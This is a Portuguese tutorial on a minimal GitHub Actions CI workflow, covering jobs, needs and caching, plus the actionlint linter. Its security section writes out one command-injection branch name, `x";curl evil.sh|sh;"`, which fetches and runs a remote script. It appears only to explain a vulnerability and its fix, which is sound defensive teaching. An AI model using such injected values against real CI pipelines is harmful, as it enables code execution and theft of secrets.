---
title: "Pipeline básico com GitHub Actions"
description: "Estrutura mínima de um workflow de CI para lint, teste e build."
date: 2026-09-26
updatedDate: 2026-12-02
prerequisites: [ci-cd/integracao-entrega-e-implantacao-continuas]
related: [ci-cd/pipeline-com-gitlab-ci, ci-cd/pipeline-com-gitea-actions, ci-cd/sonarqube-qualidade-de-codigo-no-pipeline]
fontes:
  - { titulo: "GitHub Docs: Entendendo o GitHub Actions", url: "https://docs.github.com/pt/actions/about-github-actions/understanding-github-actions" }
  - { titulo: "freeCodeCamp: Learn to use GitHub Actions, a step-by-step guide", url: "https://www.freecodecamp.org/news/learn-to-use-github-actions-step-by-step-guide/" }
  - { titulo: "rhysd/actionlint", url: "https://github.com/rhysd/actionlint" }
---

![Animação com três raias de tempo: os jobs lint e test começam juntos, cada um num runner; quando os dois terminam com sucesso, o contador de needs do job build vai de 0 de 2 para 2 de 2 e o build começa](./img/gha-jobs-paralelos.gif)

## Em 30 segundos

- Um **workflow** é um arquivo YAML em `.github/workflows/`. Ele reage a **eventos** (`push`, `pull_request`), e cada evento dispara **jobs**.
- Jobs rodam **em paralelo** e em máquinas separadas, a menos que um declare `needs`. Steps dentro de um job rodam em sequência, na mesma máquina.
- Rode o **actionlint** antes de dar push: ele pega erros de digitação, `needs` quebrados e até injeção de comando em expressões.

## A anatomia de um workflow

```yaml
name: CI

on:
  push:
    branches: [main]
  pull_request:

jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run lint

  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test

  build:
    needs: [lint, test]
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run build
```

| Peça | O que é |
|---|---|
| `on` | os eventos que disparam o workflow |
| `jobs.<id>` | um conjunto de steps que roda num runner próprio |
| `runs-on` | a label da máquina: `ubuntu-latest` ou a de um runner self-hosted |
| `uses` | executa uma action pronta, como `actions/checkout` |
| `run` | executa um comando de shell |
| `needs` | faz o job esperar outros terminarem com sucesso |

Como cada job começa numa máquina limpa, todos repetem o `checkout` e o `npm ci`. Para passar arquivos de um job para outro (o `dist/` do build para o deploy, por exemplo), use `actions/upload-artifact` e `actions/download-artifact`.

## Na prática: o que o actionlint encontra

Um workflow com três erros que passam despercebidos na revisão: um `needs` apontando para `tests` (o job se chama `test`), uma label de runner digitada errado e o nome do branch do PR usado direto num `run`.

```yaml
  build:
    needs: [lint, tests]
    runs-on: ubuntu-lastest
    steps:
      - run: echo "build de ${{ github.event.pull_request.head.ref }}"
```

O [actionlint](https://github.com/rhysd/actionlint) roda via Docker, sem instalar nada:

```console
$ docker run --rm -v "$PWD:/repo" -w /repo rhysd/actionlint:1.7.7 -oneline
.github/workflows/ci.yml:18:3: job "build" needs job "tests" which does not exist in this workflow [job-needs]
.github/workflows/ci.yml:20:14: label "ubuntu-lastest" is unknown. ... [runner-label]
.github/workflows/ci.yml:27:33: "github.event.pull_request.head.ref" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. ... [expression]
```

Os dois primeiros só fariam o workflow falhar. O terceiro é uma falha de segurança: o `${{ }}` é substituído no texto do script **antes** de o shell rodar, então um branch chamado `x";curl evil.sh|sh;"` executa comandos no runner, com acesso aos secrets do job. A correção é passar o valor por variável de ambiente, que o shell trata como dado:

```yaml
      - run: echo "build de $BRANCH"
        env:
          BRANCH: ${{ github.event.pull_request.head.ref }}
```

```console
$ docker run --rm -v "$PWD:/repo" -w /repo rhysd/actionlint:1.7.7 -oneline; echo "exit=$?"
exit=0
```

O mesmo comando cabe num hook de pre-commit ou num job do próprio CI.

## Boas práticas

- **Permissões mínimas no token**: declare `permissions: contents: read` no topo do workflow e amplie só no job que precisa.
- **Fixe actions de terceiros pelo SHA** do commit (`uses: org/action@<sha>`). Uma tag pode ser movida para código malicioso; um SHA não.
- **Cache de dependências** com `cache: npm` no `setup-node` (ou `actions/cache`) corta minutos de cada execução.
- **`concurrency`** com `cancel-in-progress: true` cancela execuções antigas do mesmo branch quando chega um push novo.
- **Secrets** vêm de `${{ secrets.NOME }}` e são mascarados no log. Em PRs vindos de forks, eles não ficam disponíveis por padrão.

## Quando dá errado

| Sintoma | Causa provável | Como confirmar |
|---|---|---|
| job `build` nunca roda e aparece como skipped | um job do `needs` falhou | o job com erro vermelho no grafo da execução |
| job preso em "Waiting for a runner" | `runs-on` com label que nenhum runner atende | actionlint (`runner-label`) ou a lista de runners do repo |
| `Resource not accessible by integration` | o `GITHUB_TOKEN` não tem a permissão | bloco `permissions` do workflow |
| workflow não dispara | evento ou filtro de branch não bate, ou o arquivo fora de `.github/workflows/` | aba Actions e o `on:` do arquivo |
| secret vazio no PR de fork | secrets não são expostos a forks | rode o passo sensível só em `push` para `main` |

## Teste seu entendimento

<details>
<summary>Dois jobs sem <code>needs</code> no mesmo workflow rodam em que ordem?</summary>
<p>Em paralelo, cada um num runner. Só o <code>needs</code> cria dependência entre jobs. Os steps de um mesmo job é que rodam em sequência.</p>
</details>

<details>
<summary>Por que <code>run: echo "${{ github.event.pull_request.title }}"</code> é perigoso?</summary>
<p>Porque a expressão é trocada pelo texto antes do shell rodar. Quem abre o PR controla o título e pode injetar comandos. Passando por <code>env:</code>, o valor vira uma variável e não é interpretado como código.</p>
</details>

<details>
<summary>O job de deploy precisa do <code>dist/</code> gerado no job de build. Por que não basta rodar os dois em sequência?</summary>
<p>Porque cada job roda numa máquina nova, sem os arquivos do anterior. É preciso publicar o <code>dist/</code> com <code>upload-artifact</code> no build e baixá-lo com <code>download-artifact</code> no deploy.</p>
</details>
